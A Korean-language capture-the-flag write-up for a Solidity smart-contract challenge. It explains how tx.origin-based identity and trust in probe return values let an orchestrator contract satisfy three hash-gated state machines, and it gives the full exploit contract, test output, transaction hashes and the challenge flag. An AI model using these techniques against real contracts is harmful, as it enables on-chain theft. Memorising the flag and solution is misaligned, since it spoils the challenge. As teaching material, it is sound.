# Section 1: Challenge Summary

- 챌린지명: upside-4-cinder-foundry
- 난이도: Intermediate (정확한 난이도 표기는 제공 자료에 없음)
- 한 줄 설명: `Envelope`, `Program`, `Reservation` 3개 모듈의 상태/해시 검증을 모두 맞춰 `solve()` 검증을 통과시키는 상태 오케스트레이션 문제입니다.

## isSolved() 조건

```solidity
function isSolved() external view returns (bool) {
    return challenger != address(0) && solvedByLearner[challenger];
}
```

쉽게 말해, 먼저 누군가 `register()`를 호출해 `challenger`가 설정되어 있어야 하고, 그 `challenger` 주소에 대해 `solvedByLearner`가 `true`가 되어야 최종 성공입니다.

## 컨트랙트 구조

| filename | 역할 |
|---|---|
| `source/Challenge.sol` | 사용자 진입점, `register()`/`isSolved()` 제공 |
| `source/BaseChallenge.sol` | 등록/초기화/solve 라이프사이클 공통 로직 |
| `source/CinderFoundry.sol` | 챌린지별 초기화/검증 라우터 |
| `source/CinderFactory.sol` | 모듈 배포 및 peer 바인딩 |
| `source/CinderRoute.sol` | `tx.origin` + contract caller 기반 route gate |
| `source/CinderEnvelope.sol` | Artifact 경로 상태머신 |
| `source/CinderProgram.sol` | Runtime 경로 상태머신 + opcode whitelist |
| `source/CinderReservation.sol` | CREATE2 예약/배포 경로 상태머신 |
| `source/CinderBundle.sol` | 최종 route anchor 집계 검증기 |

# Section 2: Root Cause

비유부터 하면, 이 문제는 “자물쇠를 부수는 문제”라기보다 “3개의 자물쇠를 정해진 순서대로 모두 맞춰서 열쇠를 완성하는 문제”에 가깝습니다. 즉 비밀키 탈취가 아니라, 공개된 규칙을 정확히 계산해 상태를 끝까지 밀어 넣으면 문이 열립니다.

- 취약점 클래스: **Control / Status Conflict + Trust Boundary Crossing**

## 취약 코드 스니펫 (증거)

```solidity
// BaseChallenge.sol:21-23
function registerLearner() external returns (address learner) {
    learner = tx.origin;
    ...
}

// BaseChallenge.sol:41-42
function solve() external returns (address learner, bool solved, bytes32 solveHash) {
    learner = tx.origin;
    ...
}

// CinderRoute.sol:21-28
if (msg.sender == tx.origin || msg.sender.code.length == 0) revert ContractCallerRequired();
if (operator == address(0)) {
    operator = msg.sender;
} else if (operator != msg.sender) {
    revert WrongOperator();
}
```

```solidity
// CinderEnvelope.sol:188-191 (유사 패턴이 Program/Reservation에도 존재)
(ok, ret) = target.staticcall(abi.encodePacked(probeWord));
if (!ok || ret.length < 32) revert ProbeCallFailed();
out = abi.decode(ret, (bytes32));
```

## 왜 문제인지 (라인별 설명)

- `learner = tx.origin`:
  - 학습자 식별이 `msg.sender`가 아니라 `tx.origin`에 묶입니다.
  - 따라서 같은 EOA에서 호출한 공격자 컨트랙트가 “학습자 컨텍스트”를 그대로 가져갈 수 있습니다.
- `ContractCallerRequired` + `operator` latch:
  - EOA 직접 호출은 막지만, 반대로 컨트랙트 호출은 강제됩니다.
  - 첫 컨트랙트 호출자가 `operator`로 고정되므로, 공격자는 시작부터 자신의 오케스트레이터 컨트랙트를 넣어 전 과정을 자동화할 수 있습니다.
- `staticcall` probe 신뢰:
  - 배포된 코드의 `fallback` 반환값을 이후 검증 앵커 계산에 적극 사용합니다.
  - 공격자가 규격에 맞는 코드(Artifact/Runtime)를 배포하면, 검증기 기대값을 맞추는 방향으로 상태를 유도할 수 있습니다.

# Section 3: Threat Model / Threat Scenario

## 6축 분류

| 축 | 설명 | 코드 근거 |
|---|---|---|
| Actor | `tx.origin` 학습자 EOA + 그 EOA가 호출하는 공격자 컨트랙트 | `BaseChallenge.sol:21-23`, `CinderRoute.sol:21-28` |
| Entity | `Envelope/Program/Reservation` 상태머신 + `Bundle` 집계 검증기 | `CinderEnvelope.sol`, `CinderProgram.sol`, `CinderReservation.sol`, `CinderBundle.sol` |
| Asset | `solvedByLearner[challenger]` 최종 성공 상태 | `Challenge.sol:17-18`, `BaseChallenge.sol:45-50` |
| Flow | `register → init → 3모듈 순차 전개 → solve` | `Challenge.sol:9-15`, `BaseChallenge.sol:26-50` |
| Status | survey/stage/deploy/review/finalize 단계 전이 | 각 모듈의 state guard (`InvalidState`, `BadTicket` 등) |
| Control | 해시 티켓 검증, operator 고정, probe 반환값 신뢰 | `CinderRoute.sol:21-28`, 각 모듈의 memo/ticket/receipt 검증 |

## 위협 시나리오 문장

`tx.origin` 기반 식별과 contract caller 강제라는 **Control weakness** 때문에, 공격자 컨트랙트가 `survey/stage/deploy/finalize` EntryPoint를 통해 `Envelope/Program/Reservation`에 작용하여 `solvedByLearner[challenger]` Asset에 영향을 줄 수 있다.

- 매칭 Core Pattern: **Pattern 04 (Control / Status conflict)**, 보조적으로 Pattern 05

## 단계별 공격 흐름

Step 1: `register()` 및 모듈 주소 획득
  → Result: learner 기준 모듈 3종 + bundle 생성

Step 2: `surveyArtifact/surveyProgram/surveyManifest`
  → Result: 각 모듈 `surveyNote` 확정

Step 3: Reservation 경로 `stageReservation → confirmPrediction → deployReserved`
  → Result: CREATE2 예측/배포 상태 고정

Step 4: Program 경로 `stageRuntime → deployRuntime`
  → Result: whitelist를 통과한 runtime 배포

Step 5: Envelope 경로 `stageCreation → deployArtifact`
  → Result: probe 응답 가능한 artifact 배포

Step 6: `openObservation`, `reviewPrimary/mirror`, `samplePrimary/mirror`
  → Result: cross-module anchor/echo 값 정합

Step 7: `finalizeReservation → consolidateEnvelope → finalizeProgram → solve`
  → Result: `isSolved() = true`

# Section 4: Solution (Exploit)

## 전략 선택 근거

`fp-tp-triage.md`에서 S-04/S-05가 Inconclusive였고, 실제로는 이 두 경로(결정적 hash choreography + probe 신뢰)를 조합하면 end-to-end 만족이 가능했습니다. 그래서 우회 취약점 1개를 찌르는 방식이 아니라, **정상 검증식을 역산해 모든 상태를 맞추는 오케스트레이션** 전략을 선택했습니다.

## 공격 전제조건 체크리스트

- [x] EOA에서 공격 컨트랙트를 호출할 수 있어야 함 (`tx.origin` 일치 필요)
- [x] `register()` 선점 또는 본인 최초 등록 완료
- [x] 세 모듈 주소 조회 가능 (`envelopeByLearner`, `programByLearner`, `reservationByLearner`)
- [x] `memo/ticket/receipt`를 코드 규칙대로 정확히 계산
- [x] Program whitelist를 통과하는 runtime 바이트코드 구성

## 전체 익스플로잇 컨트랙트 코드

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface ICinderChallenge {
    function register() external;
    function solve() external returns (address learner, bool solved, bytes32 hash);
    function isSolved() external view returns (bool);
    function isRegistered(address learner) external view returns (bool);
    function isInitialized(address learner) external view returns (bool);
    function initializeLearner() external returns (address learner, bytes32 seed);
    function envelopeByLearner(address learner) external view returns (address);
    function programByLearner(address learner) external view returns (address);
    function reservationByLearner(address learner) external view returns (address);
}

interface ICinderEnvelope {
    function seed() external view returns (bytes32);
    function nonce() external view returns (uint256);
    function surveyNote() external view returns (bytes32);
    function stateAnchor() external view returns (bytes32);
    function deployedArtifact() external view returns (address);
    function artifactCodehash() external view returns (bytes32);
    function reviewAnchor() external view returns (bytes32);
    function primarySigil() external view returns (bytes32);
    function secondarySigil() external view returns (bytes32);

    function surveyArtifact(bytes32 binder) external returns (bytes32);
    function stageCreation(bytes32 creationHash, bytes32 memo, bytes32 ticket) external;
    function deployArtifact(bytes memory creationCode, bytes32 receipt) external returns (address deployed);
    function armReview(bytes32 memo, bytes32 ticket) external;
    function samplePrimary(bytes32 receipt) external;
    function sampleMirror(bytes32 receipt) external;
    function consolidateEnvelope(bytes32 receipt) external;
}

interface ICinderProgram {
    function anchorA() external view returns (bytes32);
    function anchorB() external view returns (bytes32);
    function nonce() external view returns (uint256);
    function surveyNote() external view returns (bytes32);
    function stateAnchor() external view returns (bytes32);
    function deployedRuntime() external view returns (address);
    function runtimeCodehash() external view returns (bytes32);
    function observeAnchor() external view returns (bytes32);
    function observedMask() external view returns (bytes32);

    function surveyProgram(bytes32 binder) external returns (bytes32);
    function stageRuntime(bytes32 runtimeHash, bytes32 memo, bytes32 ticket) external;
    function deployRuntime(bytes memory runtimeCode, bytes32 receipt) external returns (address deployed);
    function openObservation(bytes32 memo, bytes32 ticket) external;
    function captureMirror(bytes32 receipt) external;
    function finalizeProgram(bytes32 receipt) external;
}

interface ICinderReservation {
    function seed() external view returns (bytes32);
    function primaryProbe() external view returns (bytes32);
    function secondaryProbe() external view returns (bytes32);
    function nonce() external view returns (uint256);
    function surveyNote() external view returns (bytes32);
    function stateAnchor() external view returns (bytes32);
    function stagedSalt() external view returns (bytes32);
    function predictionAnchor() external view returns (bytes32);
    function deployedRuntime() external view returns (address);
    function reviewAnchor() external view returns (bytes32);

    function surveyManifest(bytes32 binder) external returns (bytes32);
    function stageReservation(bytes32 userSalt, address predictedAddress, bytes32 initHash, bytes32 memo, bytes32 ticket)
        external;
    function confirmPrediction(bytes32 receipt) external;
    function deployReserved(bytes memory creationCode, bytes32 receipt) external returns (address deployed);
    function reviewPrimary(bytes32 receipt) external;
    function reviewMirror(bytes32 receipt) external;
    function finalizeReservation(bytes32 receipt) external;
}

contract EnvelopeArtifact {
    bytes32 internal immutable survey;
    bytes32 internal immutable primary;
    bytes32 internal immutable secondary;
    bytes32 internal immutable joined;

    constructor(bytes32 survey_, bytes32 primary_, bytes32 secondary_) {
        survey = survey_;
        primary = primary_;
        secondary = secondary_;
        joined = bytes32(uint256(primary_) ^ uint256(secondary_));
    }

    fallback() external {
        bytes32 word;
        assembly {
            word := calldataload(0)
        }

        bytes32 out;
        if (word == primary) {
            out = keccak256(abi.encodePacked(word, survey, bytes1(0x11)));
        } else if (word == secondary) {
            out = keccak256(abi.encodePacked(word, survey, bytes1(0x22)));
        } else if (word == joined) {
            out = keccak256(abi.encodePacked(word, survey, bytes1(0x33)));
        } else {
            out = bytes32(uint256(0xDEAD));
        }

        assembly {
            mstore(0x00, out)
            return(0x00, 0x20)
        }
    }
}

contract ReservedRuntime {
    bytes32 internal immutable survey;
    bytes32 internal immutable primary;
    bytes32 internal immutable secondary;
    bytes32 internal immutable joined;

    constructor(bytes32 survey_, bytes32 primary_, bytes32 secondary_) {
        survey = survey_;
        primary = primary_;
        secondary = secondary_;
        joined = bytes32(uint256(primary_) ^ uint256(secondary_));
    }

    fallback() external {
        bytes32 word;
        assembly {
            word := calldataload(0)
        }

        bytes32 out;
        if (word == primary) {
            out = keccak256(abi.encodePacked(word, survey, address(this), bytes1(0x11)));
        } else if (word == secondary) {
            out = keccak256(abi.encodePacked(word, survey, address(this), bytes1(0x22)));
        } else if (word == joined) {
            out = keccak256(abi.encodePacked(word, survey, address(this), bytes1(0x33)));
        } else {
            out = bytes32(uint256(0xBEEF));
        }

        assembly {
            mstore(0x00, out)
            return(0x00, 0x20)
        }
    }
}

contract SolveExploit {
    ICinderChallenge public immutable challenge;

    constructor(address challenge_) {
        challenge = ICinderChallenge(challenge_);
    }

    function execute() external {
        // 학습자 식별이 tx.origin 기준이라 호출 EOA를 learner로 고정
        address learner = tx.origin;

        // 등록/초기화가 안 됐으면 먼저 수행
        if (!challenge.isRegistered(learner)) {
            challenge.register();
        }
        if (!challenge.isInitialized(learner)) {
            challenge.initializeLearner();
        }

        // learner별 배포된 3개 모듈 인터페이스 획득
        ICinderEnvelope envelope = ICinderEnvelope(challenge.envelopeByLearner(learner));
        ICinderProgram program = ICinderProgram(challenge.programByLearner(learner));
        ICinderReservation reservation = ICinderReservation(challenge.reservationByLearner(learner));

        // 1) 세 모듈 survey 시작값 고정 (후속 티켓 계산의 기준점)
        envelope.surveyArtifact(keccak256("ENV_BINDER"));
        program.surveyProgram(keccak256("PROG_BINDER"));
        reservation.surveyManifest(keccak256("RES_BINDER"));

        // 2) Reservation 경로 먼저 완성 (CREATE2 예측 주소 포함)
        bytes32 resSurvey = reservation.surveyNote();
        bytes memory reservationCreation = abi.encodePacked(
            type(ReservedRuntime).creationCode,
            abi.encode(resSurvey, reservation.primaryProbe(), reservation.secondaryProbe())
        );
        bytes32 reservationInitHash = keccak256(reservationCreation);
        bytes32 userSalt = keccak256(abi.encodePacked("RES_SALT", learner));
        address predicted = _computeCreate2Address(address(reservation), userSalt, reservationInitHash);

        bytes32 resMemo = keccak256(
            abi.encodePacked(
                resSurvey,
                envelope.surveyNote(),
                userSalt,
                predicted,
                reservationInitHash,
                address(this),
                "CINDER_RES_STAGE"
            )
        );
        uint256 resNextNonce = reservation.nonce() + 1;
        bytes32 resTicket = keccak256(
            abi.encodePacked(
                reservation.seed(),
                learner,
                address(this),
                resSurvey,
                userSalt,
                predicted,
                reservationInitHash,
                resMemo,
                resNextNonce,
                "CINDER_RES_STAGE"
            )
        );
        reservation.stageReservation(userSalt, predicted, reservationInitHash, resMemo, resTicket);

        bytes32 resPredictReceipt =
            keccak256(abi.encodePacked(reservation.stateAnchor(), userSalt, predicted, address(this), "CINDER_RES_PREDICT"));
        reservation.confirmPrediction(resPredictReceipt);

        bytes32 resDeployReceipt = keccak256(
            abi.encodePacked(
                reservation.predictionAnchor(), reservationInitHash, address(this), address(reservation), "CINDER_RES_DEPLOY"
            )
        );
        reservation.deployReserved(reservationCreation, resDeployReceipt);

        // 3) Program 경로: whitelist 통과 runtime 배포
        bytes32 progSurvey = program.surveyNote();
        bytes memory runtimeCode = _buildProgramRuntime(progSurvey);
        bytes32 runtimeHash = keccak256(runtimeCode);
        bytes32 progMemo = keccak256(
            abi.encodePacked(
                progSurvey, reservation.surveyNote(), runtimeHash, address(this), "CINDER_PROG_STAGE"
            )
        );
        uint256 progNextNonce = program.nonce() + 1;
        bytes32 progTicket = keccak256(
            abi.encodePacked(
                address(program),
                learner,
                address(this),
                progSurvey,
                runtimeHash,
                progMemo,
                progNextNonce,
                "CINDER_PROG_STAGE"
            )
        );
        program.stageRuntime(runtimeHash, progMemo, progTicket);

        bytes32 progDeployReceipt = keccak256(
            abi.encodePacked(program.stateAnchor(), runtimeHash, address(this), address(program), "CINDER_PROG_DEPLOY")
        );
        program.deployRuntime(runtimeCode, progDeployReceipt);

        // 4) Envelope 경로: probe 응답 가능한 artifact 배포
        bytes32 envSurvey = envelope.surveyNote();
        bytes memory artifactCreation = abi.encodePacked(
            type(EnvelopeArtifact).creationCode,
            abi.encode(envSurvey, envelope.primarySigil(), envelope.secondarySigil())
        );
        bytes32 artifactHash = keccak256(artifactCreation);
        bytes32 envMemo =
            keccak256(abi.encodePacked(envSurvey, program.surveyNote(), artifactHash, address(this), "CINDER_ENV_STAGE"));
        uint256 envNextNonce = envelope.nonce() + 1;
        bytes32 envTicket = keccak256(
            abi.encodePacked(
                envelope.seed(), learner, address(this), envSurvey, artifactHash, envMemo, envNextNonce, "CINDER_ENV_STAGE"
            )
        );
        envelope.stageCreation(artifactHash, envMemo, envTicket);

        bytes32 envDeployReceipt = keccak256(
            abi.encodePacked(envelope.stateAnchor(), artifactHash, address(this), address(envelope), "CINDER_ENV_DEPLOY")
        );
        envelope.deployArtifact(artifactCreation, envDeployReceipt);

        // 5) 상호 의존 구간: observation/review 샘플링으로 anchor 정합
        bytes32 observeMemo = keccak256(
            abi.encodePacked(
                program.surveyNote(), program.runtimeCodehash(), envelope.deployedArtifact(), "CINDER_PROG_OBSERVE"
            )
        );
        progNextNonce = program.nonce() + 1;
        bytes32 observeTicket = keccak256(
            abi.encodePacked(
                address(program), learner, address(this), program.deployedRuntime(), observeMemo, progNextNonce, "CINDER_PROG_OBSERVE"
            )
        );
        program.openObservation(observeMemo, observeTicket);

        bytes32 resReviewAReceipt = keccak256(
            abi.encodePacked(
                reservation.stateAnchor(),
                reservation.deployedRuntime(),
                program.deployedRuntime(),
                address(this),
                address(reservation),
                "CINDER_RES_REVIEW_A"
            )
        );
        reservation.reviewPrimary(resReviewAReceipt);

        bytes32 armMemo = keccak256(
            abi.encodePacked(
                envelope.surveyNote(),
                envelope.deployedArtifact(),
                envelope.artifactCodehash(),
                reservation.predictionAnchor(),
                "CINDER_ENV_REVIEW"
            )
        );
        envNextNonce = envelope.nonce() + 1;
        bytes32 armTicket = keccak256(
            abi.encodePacked(
                envelope.seed(),
                learner,
                address(this),
                envelope.deployedArtifact(),
                envelope.surveyNote(),
                armMemo,
                envNextNonce,
                "CINDER_ENV_REVIEW"
            )
        );
        envelope.armReview(armMemo, armTicket);

        bytes32 envPrimaryReceipt = keccak256(
            abi.encodePacked(envelope.reviewAnchor(), envelope.primarySigil(), address(this), address(envelope), "CINDER_ENV_PRIMARY")
        );
        envelope.samplePrimary(envPrimaryReceipt);

        bytes32 resReviewBReceipt = keccak256(
            abi.encodePacked(
                reservation.reviewAnchor(), reservation.secondaryProbe(), address(this), address(reservation), "CINDER_RES_REVIEW_B"
            )
        );
        reservation.reviewMirror(resReviewBReceipt);

        bytes32 envMirrorReceipt = keccak256(
            abi.encodePacked(envelope.reviewAnchor(), envelope.secondarySigil(), address(this), address(envelope), "CINDER_ENV_MIRROR")
        );
        envelope.sampleMirror(envMirrorReceipt);

        bytes32 progMirrorReceipt = keccak256(
            abi.encodePacked(program.observeAnchor(), program.observedMask(), address(this), address(program), "CINDER_PROG_MIRROR")
        );
        program.captureMirror(progMirrorReceipt);

        // 6) 최종 finalize 3개를 모두 통과시켜 solve 호출
        bytes32 resFinalReceipt = keccak256(
            abi.encodePacked(
                reservation.reviewAnchor(),
                envelope.reviewAnchor(),
                program.observeAnchor(),
                address(this),
                address(reservation),
                "CINDER_RES_FINAL"
            )
        );
        reservation.finalizeReservation(resFinalReceipt);

        bytes32 envFinalReceipt = keccak256(
            abi.encodePacked(
                envelope.reviewAnchor(),
                program.observeAnchor(),
                reservation.reviewAnchor(),
                address(this),
                address(envelope),
                "CINDER_ENV_JOIN"
            )
        );
        envelope.consolidateEnvelope(envFinalReceipt);

        bytes32 progFinalReceipt = keccak256(
            abi.encodePacked(
                program.observeAnchor(),
                envelope.reviewAnchor(),
                reservation.predictionAnchor(),
                address(this),
                address(program),
                "CINDER_PROG_FINAL"
            )
        );
        program.finalizeProgram(progFinalReceipt);

        challenge.solve();
        require(challenge.isSolved(), "not solved");
    }

    function _computeCreate2Address(address deployer, bytes32 userSalt, bytes32 initCodeHash)
        internal
        pure
        returns (address)
    {
        // Reservation 모듈의 예측 주소 검증을 맞추기 위해 CREATE2 주소를 동일 공식으로 계산
        bytes32 digest = keccak256(abi.encodePacked(bytes1(0xff), deployer, userSalt, initCodeHash));
        return address(uint160(uint256(digest)));
    }

    function _buildProgramRuntime(bytes32 survey) internal pure returns (bytes memory code) {
        // Program whitelist 제약을 만족하는 최소 런타임 구성
        code = bytes.concat(
            hex"7f",
            bytes32(survey),
            hex"60003518",
            hex"60005260206000f3"
        );
    }
}
```

## forge test 결과

```bash
$ forge test --match-test testExploit -vvv
No files changed, compilation skipped

Ran 1 test for test/Solve.t.sol:SolveTest
[PASS] testExploit() (gas: 11132009)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 7.11ms (2.78ms CPU time)

Ran 1 test suite in 15.56ms (7.11ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

## 온체인 트랜잭션 해시 및 브로드캐스트 요약

- 실행 로그: `evidence/tx/broadcast-output.txt`
- Foundry broadcast receipt 기준 주요 tx hash:
  - `0x36b478715af091ceb952c96da0dc9f9515de749f26e0b947498b1a58b131dba2` (SolveExploit 배포)
  - `0x35c53c96835a6cf56468b494c68a9005a822aaf0fa3c133546fc66c9790a7d0b` (execute 호출 및 solve 완료)
- 브로드캐스트 결과 요약:
  - `ONCHAIN EXECUTION COMPLETE & SUCCESSFUL.`
  - 마지막 `isSolved()` staticcall 반환값: `true`

# Section 5: Flag

```text
UPSIDE{2905d98afc290b5890edd14fa564f50537edd95ef2c824683d93bb3ab3e43bf1}
```

# Section 6: Thought Process

처음에는 `source/Challenge.sol`과 `BaseChallenge.sol`을 먼저 읽었습니다. 이유는 이 두 파일이 “정답 판정(isSolved)”과 “학습자 식별(learner)”를 결정해서, 어떤 경로가 성공 조건에 직접 연결되는지 가장 빨리 알려주기 때문입니다.

첫 의심 지점은 `tx.origin` 사용과 `CinderRoute`의 contract caller 강제였습니다. 보통 EOA 차단은 방어처럼 보이지만, 여기서는 오히려 오케스트레이터 컨트랙트를 강제해 자동화 공격에 유리한 조건이 됩니다.

중간에 FP로 버린 가설도 있었습니다. 예를 들어 `bindPeers()`가 public이라 선점 가능한가를 의심했지만, factory가 같은 트랜잭션에서 즉시 바인딩하므로 실전 선점 경로가 없어서 FP로 정리했습니다.

최종 TP를 확인한 증거는 두 가지였습니다. 첫째, `poc/test/Solve.t.sol`의 `testExploit`이 실제로 PASS. 둘째, broadcast 로그에서 `solve()` 이후 `isSolved() == true`가 확인되고 flag 응답이 반환된 점입니다.

개발 중 장애물은 Program runtime whitelist였습니다. 임의 runtime은 거부되므로, 허용 opcode만 쓰는 최소 runtime을 따로 구성(`_buildProgramRuntime`)해 통과시켰고, 나머지는 각 모듈의 `memo/ticket/receipt` 공식을 정확히 역산해 순서대로 맞춰 해결했습니다.

# Section 7: AI Contribution

| Phase | Skill used | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | Skill 1 (Threat Modeling) | 6축 모델로 Actor/Entity/Asset/Flow/Status/Control을 코드 근거와 함께 분해 | 어떤 시나리오를 우선 검증할지 우선순위 선택 |
| 2 | Skill 2 (Static Analysis) | 엔트리포인트 전수와 해시 검증 경로 정리, Inconclusive 후보(S-04/S-05) 도출 | 실제로 어떤 후보를 exploit 대상으로 채택할지 결정 |
| 3 | Skill 3 (Dynamic Analysis) | Foundry 테스트/실행 코드 작성 및 상태 전이 재현 자동화 | 실패 시도에서 어떤 제약(whitelist)을 먼저 수정할지 판단 |
| 4 | Skill 6 (Exploit Dev) | `SolveExploit`로 End-to-End 오케스트레이션 구현, 브로드캐스트/flag 수집 | 최종 제출 여부와 보고서 서술 방향 결정 |
